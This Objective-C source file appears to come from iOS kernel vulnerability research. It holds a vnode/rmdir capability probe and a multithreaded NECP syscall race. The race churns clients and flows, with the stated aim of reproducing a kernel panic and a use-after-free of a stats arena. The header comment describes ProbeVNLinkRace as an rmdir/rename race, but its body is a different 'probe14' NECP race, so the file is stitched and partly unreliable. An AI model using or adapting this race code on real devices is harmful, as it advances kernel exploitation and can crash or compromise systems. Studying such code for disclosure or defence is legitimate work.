// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v14 probe: NECP stats-arena race - reproduce in-run panic + mincore oracle for close-path undercount ----
//
// probe11 (no ballast, 12s churn) panicked in necp_client_remove_flow ->
// necp_destroy_client_flow_registration -> necp_arena_info_free on
// VERIFY(nai_chain.le_next == NULL && nai_chain.le_prev == NULL): the old
// unlocked stats_arena release (27.3 moved it under the fd_data lock) dropped
// nai_use_count 1->0 while the arena was still attached to stats_arena_list.
// probe12 (1/2/3.5/5s) and probe14 (32-flow ballast, 8/12/16/20s) all closed
// cleanly; this probe distinguishes the hypotheses:
//   - H1: probe11's undercount is reproducible under the same no-ballast 12s
//         churn;
//   - H2: close-path D<0 (overcount leak) vs D=0 can be told apart by whether
//         the stats arena user mapping (returned stats_addr from ADD_FLOW)
//         survives close(): necp_arena_info_free() calls skmem_arena_munmap
//         (IOSKMapperDestroy) only when the last flow release reaches 0; if
//         stored use_count is overcounted (D<0), the arena is never freed and
//         the mapping remains mapped in our task.
// mincore(addr,1,vec) on our own task mapping: 0 => mapped, -1/ENOMEM =>
// unmapped.  Phase A validates the oracle with a no-churn open/2-flow/close:
// pre_mapped=1, post_mapped=0 expected.
//
// Phase B attempts (3 client-cycle workers ADD client -> 4x stats flow ->
// REMOVE client; 3 flow-cycle workers REMOVE_FLOW -> ADD_FLOW(stats);
// 2 scheduler bogus REMOVE workers):
//   B1: no ballast, 12.0s  (exact probe11 B1 worker/churn config)
//   B2: no ballast, 16.0s
//   B3: ballast 8 clients x 4 stats flows (32 flows), 16.0s
// After stop+join: log, close(fd).  If D>=1 at close the chain is cleared in
// necp_stats_arenas_destroy(TRUE), flow releases free nai, a stale release
// reads freed (zeroed) nai+0x60 and panics VERIFY(nai->nai_use_count > 0)
// (or active VERIFY(>=2) if stored<2).  If close returns cleanly:
// post_mapped=1 => D<0 (overcount leak), post_mapped=0 => D=0/no lost update.

#include <sys/mman.h>

#define SYS_NECP_OPEN 501
#define SYS_NECP_CLIENT_ACTION 502

#define P14_STATS_SIZE 168u
#define P14_CCLIENT_FLOWS 4
#define P14_BALL_CLIENTS 8
#define P14_BALL_FLOWS 4
#define P14_NCLIENT_WORKERS 3
#define P14_NFLOW_WORKERS 3
#define P14_NSCHED 2
#define P14_NWORKERS (P14_NCLIENT_WORKERS + P14_NFLOW_WORKERS + P14_NSCHED)
#define P14_OFF_FLOW P14_NCLIENT_WORKERS
#define P14_OFF_SCHED (P14_OFF_FLOW + P14_NFLOW_WORKERS)

struct p14_warg {
    int kind;
    int idx;
    uint8_t cid[16];
    uint8_t regid[16];
};

static atomic_int g_p14_stop;
static atomic_int g_p14_fd;
static atomic_long g_p14_add_client_ok, g_p14_add_client_err;
static atomic_long g_p14_add_flow_ok, g_p14_add_flow_stats, g_p14_add_flow_err;
static atomic_long g_p14_rm_flow_ok, g_p14_rm_flow_err;
static atomic_long g_p14_rm_client_ok, g_p14_rm_client_err;
static atomic_long g_p14_cycles, g_p14_sched_calls, g_p14_bogus_ok, g_p14_sched_other;

static int p14_uuid_nonzero(const uint8_t *p) {
    for (int i = 0; i < 16; i++) {
        if (p[i]) return 1;
    }
    return 0;
}

static int p14_uuid_equal(const uint8_t *a, const uint8_t *b) {
    return memcmp(a, b, 16) == 0;
}

static long p14_add_client(int fd, uint8_t *cid) {
    memset(cid, 0, 16);
    uint8_t params[9];
    params[0] = 250;                 // NECP_CLIENT_PARAMETER_FLAGS
    uint32_t tlvlen = 4;
    uint32_t flagsv = 0;
    memcpy(params + 1, &tlvlen, 4);
    memcpy(params + 5, &flagsv, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 1, cid, (size_t)16, params, (size_t)9);
}

static long p14_add_flow(int fd, const uint8_t *cid, uint8_t *buf) {
    memset(buf, 0, 60);
    uint16_t flags = 0;
    uint16_t sc = 1;
    memcpy(buf + 32, &flags, 2);
    memcpy(buf + 34, &sc, 2);
    uint32_t st = 1, sv = 1, ss = P14_STATS_SIZE;   // TCP, ver 1, size 168
    memcpy(buf + 36, &st, 4);
    memcpy(buf + 40, &sv, 4);
    memcpy(buf + 44, &ss, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 17, cid, (size_t)16, buf, (size_t)60);
}

static long p14_remove_flow(int fd, const uint8_t *regid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 18, regid, (size_t)16, NULL, (size_t)0);
}

static long p14_remove_client(int fd, const uint8_t *cid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, cid, (size_t)16, NULL, (size_t)0);
}

static long p14_remove_bogus(int fd) {
    static const uint8_t bogus[16] = {
        0xde, 0xad, 0xbe, 0xef, 0x11, 0x22, 0x33, 0x44,
        0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc
    };
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, bogus, (size_t)16, NULL, (size_t)0);
}

static void *p14_worker(void *arg) {
    struct p14_warg *wa = (struct p14_warg *)arg;
    int fd = atomic_load(&g_p14_fd);

    if (wa->kind == 0) {
        // client-cycle: ADD client, 4 stats flows, REMOVE client
        while (!atomic_load(&g_p14_stop)) {
            uint8_t cid[16];
            long r = p14_add_client(fd, cid);
            int e = errno;
            if (r != 0) {
                atomic_fetch_add(&g_p14_add_client_err, 1);
                if (e == ENOENT || e == EINVAL || e == EBADF) usleep(20);
                continue;
            }
            atomic_fetch_add(&g_p14_add_client_ok, 1);
            for (int k = 0; k < P14_CCLIENT_FLOWS; k++) {
                uint8_t buf[60];
                long fr = p14_add_flow(fd, cid, buf);
                if (fr == 0) {
                    atomic_fetch_add(&g_p14_add_flow_ok, 1);
                    uint64_t su = 0;
                    memcpy(&su, buf + 52, 8);
                    if (su) atomic_fetch_add(&g_p14_add_flow_stats, 1);
                } else {
                    atomic_fetch_add(&g_p14_add_flow_err, 1);
                    break;
                }
            }
            long rr = p14_remove_client(fd, cid);
            if (rr == 0) atomic_fetch_add(&g_p14_rm_client_ok, 1);
            else atomic_fetch_add(&g_p14_rm_client_err, 1);
            atomic_fetch_add(&g_p14_cycles, 1);
        }
    } else if (wa->kind == 1) {
        // flow-cycle on persistent client: REMOVE_FLOW, ADD_FLOW(+stats)
        int have = p14_uuid_nonzero(wa->regid);
        while (!atomic_load(&g_p14_stop)) {
            if (have) {
                long rr = p14_remove_flow(fd, wa->regid);
                int re = errno;
                if (rr == 0) {
                    atomic_fetch_add(&g_p14_rm_flow_ok, 1);
                    have = 0;
                } else {
                    atomic_fetch_add(&g_p14_rm_flow_err, 1);
                    if (re == ENOENT) have = 0;
                    else { usleep(20); continue; }
                }
            }
            uint8_t buf[60];
            long fr = p14_add_flow(fd, wa->cid, buf);
            int fe = errno;
            if (fr == 0) {
                atomic_fetch_add(&g_p14_add_flow_ok, 1);
                uint64_t su = 0;
                memcpy(&su, buf + 52, 8);
                if (su) atomic_fetch_add(&g_p14_add_flow_stats, 1);
                memcpy(wa->regid, buf + 16, 16);
                have = p14_uuid_nonzero(wa->regid);
            } else {
                atomic_fetch_add(&g_p14_add_flow_err, 1);
                if (fe == ENOENT || fe == EINVAL) usleep(30);
            }
            atomic_fetch_add(&g_p14_cycles, 1);
        }
    } else {
        // scheduler: bogus REMOVE to hit the use_count==3 idle check
        while (!atomic_load(&g_p14_stop)) {
            long r = p14_remove_bogus(fd);
            int e = errno;
            atomic_fetch_add(&g_p14_sched_calls, 1);
            if (r == 0) atomic_fetch_add(&g_p14_bogus_ok, 1);
            else if (e != ENOENT) atomic_fetch_add(&g_p14_sched_other, 1);
        }
    }
    return NULL;
}

static int p14_mapping_present(uint64_t uaddr) {
    if (uaddr == 0) return -1;
    unsigned char vec[1] = { 0 };
    errno = 0;
    int r = mincore((void *)(uintptr_t)uaddr, (size_t)1, (char *)vec);
    if (r == 0) return 1;
    return 0;   // ENOMEM when the address no longer has a VM mapping
}

static void p14_reset_counters(void) {
    atomic_store(&g_p14_add_client_ok, 0);
    atomic_store(&g_p14_add_client_err, 0);
    atomic_store(&g_p14_add_flow_ok, 0);
    atomic_store(&g_p14_add_flow_stats, 0);
    atomic_store(&g_p14_add_flow_err, 0);
    atomic_store(&g_p14_rm_flow_ok, 0);
    atomic_store(&g_p14_rm_flow_err, 0);
    atomic_store(&g_p14_rm_client_ok, 0);
    atomic_store(&g_p14_rm_client_err, 0);
    atomic_store(&g_p14_cycles, 0);
    atomic_store(&g_p14_sched_calls, 0);
    atomic_store(&g_p14_bogus_ok, 0);
    atomic_store(&g_p14_sched_other, 0);
}

void ProbeVNLinkRace(void) {
    [[ProbeLog shared] log:@"probe14: start (v14) NECP stats-arena race -> close-path premature free / stale release"];

    // ================= Phase A: capability =================
    {
        errno = 0;
        long fd = syscall(SYS_NECP_OPEN, 0);
        int e = errno;
        [[ProbeLog shared] log:@"probe14: A necp_open(0) -> fd=%ld errno=%d", fd, e];
        if (fd >= 0) {
            uint8_t c1[16], c2[16];
            uint64_t su1 = 0;
            memset(c1, 0, 16);
            memset(c2, 0, 16);
            long r1 = p14_add_client((int)fd, c1);
            int e1 = errno;
            long r2 = p14_add_client((int)fd, c2);
            int e2 = errno;
            [[ProbeLog shared] log:@"probe14: A ADD c1 r=%ld e=%d nz=%d ; ADD c2 r=%ld e=%d nz=%d distinct=%d",
                r1, e1, p14_uuid_nonzero(c1), r2, e2, p14_uuid_nonzero(c2), !p14_uuid_equal(c1, c2)];
            if (r1 == 0 && r2 == 0) {
                uint8_t b1[60], b2[60];
                long f1 = p14_add_flow((int)fd, c1, b1);
                int fe1 = errno;
                memcpy(&su1, b1 + 52, 8);
                long f2 = p14_add_flow((int)fd, c2, b2);
                int fe2 = errno;
                uint64_t su2 = 0;
                memcpy(&su2, b2 + 52, 8);
                [[ProbeLog shared] log:@"probe14: A ADD_FLOW c1 r=%ld e=%d reg=%d stats=%d ; c2 r=%ld e=%d reg=%d stats=%d",
                    f1, fe1, p14_uuid_nonzero(b1 + 16), su1 != 0,
                    f2, fe2, p14_uuid_nonzero(b2 + 16), su2 != 0];
                [[ProbeLog shared] log:@"probe14: A pre_mapped su1=%d su2=%d (expect 1/1 while arena alive)",
                    p14_mapping_present(su1), p14_mapping_present(su2)];
                if (f1 == 0 && p14_uuid_nonzero(b1 + 16)) {
                    long rr = p14_remove_flow((int)fd, b1 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe14: A REMOVE_FLOW c1 r=%ld e=%d", rr, re];
                }
                if (f2 == 0 && p14_uuid_nonzero(b2 + 16)) {
                    long rr = p14_remove_flow((int)fd, b2 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe14: A REMOVE_FLOW c2 r=%ld e=%d", rr, re];
                }
                long rc1 = p14_remove_client((int)fd, c1);
                int ec1 = errno;
                long rc2 = p14_remove_client((int)fd, c2);
                int ec2 = errno;
                [[ProbeLog shared] log:@"probe14: A REMOVE c1 r=%ld e=%d ; REMOVE c2 r=%ld e=%d", rc1, ec1, rc2, ec2];
            }
            close((int)fd);
            [[ProbeLog shared] log:@"probe14: A after close: su1_mapped=%d (expect 0 if nai freed/unmapped; 1 => arena leak)",
                p14_mapping_present(su1)];
        }
    }

    // ================= Phase B: close-path attempts =================
    {
        static const double durs[3] = { 12.0, 16.0, 16.0 };
        static const int bcl[3] = { 0, 0, 8 };
        static const int bfl[3] = { 0, 0, 4 };
        for (int attempt = 1; attempt <= 3; attempt++) {
            double dur = durs[attempt - 1];
            int ballast_target_clients = bcl[attempt - 1];
            int ballast_target_flows = bfl[attempt - 1];
            atomic_store(&g_p14_stop, 0);
            p14_reset_counters();

            errno = 0;
            int fd = (int)syscall(SYS_NECP_OPEN, 0);
            if (fd < 0) {
                [[ProbeLog shared] log:@"probe14: B%d necp_open failed errno=%d", attempt, errno];
                usleep(100000);
                continue;
            }
            atomic_store(&g_p14_fd, fd);

            // Ballast (only when bcl>0): clients x stats flows, never touched during churn
            uint64_t probe_uaddr = 0;
            int ballast_clients = 0;
            int ballast_flows = 0;
            for (int i = 0; i < ballast_target_clients; i++) {
                uint8_t cid[16];
                memset(cid, 0, 16);
                long r = p14_add_client(fd, cid);
                if (r == 0 && p14_uuid_nonzero(cid)) {
                    ballast_clients++;
                    for (int k = 0; k < ballast_target_flows; k++) {
                        uint8_t buf[60];
                        long f = p14_add_flow(fd, cid, buf);
                        if (f == 0) {
                            ballast_flows++;
                            if (probe_uaddr == 0) {
                                uint64_t su = 0;
                                memcpy(&su, buf + 52, 8);
                                if (su) probe_uaddr = su;
                            }
                        } else break;
                    }
                }
            }

            static struct p14_warg wargs[P14_NWORKERS];
            memset(wargs, 0, sizeof(wargs));
            for (int i = 0; i < P14_NWORKERS; i++) {
                wargs[i].idx = i;
                if (i < P14_NCLIENT_WORKERS) wargs[i].kind = 0;
                else if (i < P14_OFF_SCHED) wargs[i].kind = 1;
                else wargs[i].kind = 2;
            }

            int pre_ok = 0;
            for (int i = 0; i < P14_NFLOW_WORKERS; i++) {
                struct p14_warg *wa = &wargs[P14_OFF_FLOW + i];
                uint8_t cid[16];
                uint8_t buf[60];
                memset(cid, 0, 16);
                long r = p14_add_client(fd, cid);
                int e = errno;
                if (r == 0 && p14_uuid_nonzero(cid)) {
                    memcpy(wa->cid, cid, 16);
                    long f = p14_add_flow(fd, wa->cid, buf);
                    int fe = errno;
                    if (f == 0) {
                        memcpy(wa->regid, buf + 16, 16);
                        pre_ok++;
                        if (probe_uaddr == 0) {
                            uint64_t su = 0;
                            memcpy(&su, buf + 52, 8);
                            if (su) probe_uaddr = su;
                        }
                    } else {
                        [[ProbeLog shared] log:@"probe14: B%d pre ADD_FLOW flow-worker %d r=%ld e=%d", attempt, i, f, fe];
                    }
                } else {
                    [[ProbeLog shared] log:@"probe14: B%d pre ADD client flow-worker %d r=%ld e=%d", attempt, i, r, e];
                }
            }

            [[ProbeLog shared] log:@"probe14: B%d fd=%d dur=%.1fs ballast=%dcl/%dfl pre_flow=%d workers=%d (c=%d f=%d s=%d)",
                attempt, fd, dur, ballast_clients, ballast_flows, pre_ok, P14_NWORKERS, P14_NCLIENT_WORKERS, P14_NFLOW_WORKERS, P14_NSCHED];

            pthread_t th[P14_NWORKERS];
            int started = 0;
            for (int i = 0; i < P14_NWORKERS; i++) {
                if (pthread_create(&th[i], NULL, p14_worker, &wargs[i]) == 0) started++;
            }

            double t0 = vnl_now();
            double tlast = t0;
            while (started > 0 && (vnl_now() - t0) < dur) {
                usleep(200000);
                double tl = vnl_now();
                if (tl - tlast >= 2.0 && (vnl_now() - t0) < (dur - 0.25)) {
                    tlast = tl;
                    [[ProbeLog shared] log:@"probe14: B%d t=%.1f/%.1fs cyc=%ld ac{%ld/%ld} af{%ld/%ld/%ld} rf{%ld/%ld} rc{%ld/%ld} sched=%ld oth=%ld",
                        attempt, tl - t0, dur,
                        (long)atomic_load(&g_p14_cycles),
                        (long)atomic_load(&g_p14_add_client_ok), (long)atomic_load(&g_p14_add_client_err),
                        (long)atomic_load(&g_p14_add_flow_ok), (long)atomic_load(&g_p14_add_flow_stats), (long)atomic_load(&g_p14_add_flow_err),
                        (long)atomic_load(&g_p14_rm_flow_ok), (long)atomic_load(&g_p14_rm_flow_err),
                        (long)atomic_load(&g_p14_rm_client_ok), (long)atomic_load(&g_p14_rm_client_err),
                        (long)atomic_load(&g_p14_sched_calls), (long)atomic_load(&g_p14_sched_other)];
                }
            }

            atomic_store(&g_p14_stop, 241);
            for (int i = 0; i < started; i++) pthread_join(th[i], NULL);

            [[ProbeLog shared] log:@"probe14: B%d churn done cyc=%ld ac{%ld/%ld} af{%ld/%ld/%ld} rf{%ld/%ld} rc{%ld/%ld} sched=%ld bogus_ok=%ld oth=%ld",
                attempt,
                (long)atomic_load(&g_p14_cycles),
                (long)atomic_load(&g_p14_add_client_ok), (long)atomic_load(&g_p14_add_client_err),
                (long)atomic_load(&g_p14_add_flow_ok), (long)atomic_load(&g_p14_add_flow_stats), (long)atomic_load(&g_p14_add_flow_err),
                (long)atomic_load(&g_p14_rm_flow_ok), (long)atomic_load(&g_p14_rm_flow_err),
                (long)atomic_load(&g_p14_rm_client_ok), (long)atomic_load(&g_p14_rm_client_err),
                (long)atomic_load(&g_p14_sched_calls), (long)atomic_load(&g_p14_bogus_ok), (long)atomic_load(&g_p14_sched_other)];

            [[ProbeLog shared] log:@"probe14: B%d closing fd now: ballast=%dcl/%dfl pre_flow=%d live=%d probe_mapped=%d (D>=1 => free+stale release panic; clean D<0 leaves mapped=1)",
                attempt, ballast_clients, ballast_flows, pre_ok, ballast_flows + pre_ok, p14_mapping_present(probe_uaddr)];
            close(fd);
            [[ProbeLog shared] log:@"probe14: B%d close(fd=%d) returned cleanly; post_mapped=%d (1=>overcount leak D<0, 0=>D=0/no lost updates)",
                attempt, fd, p14_mapping_present(probe_uaddr)];
            usleep(300000);
        }
    }

    [[ProbeLog shared] log:@"probe14: all attempts completed without panic"];
}
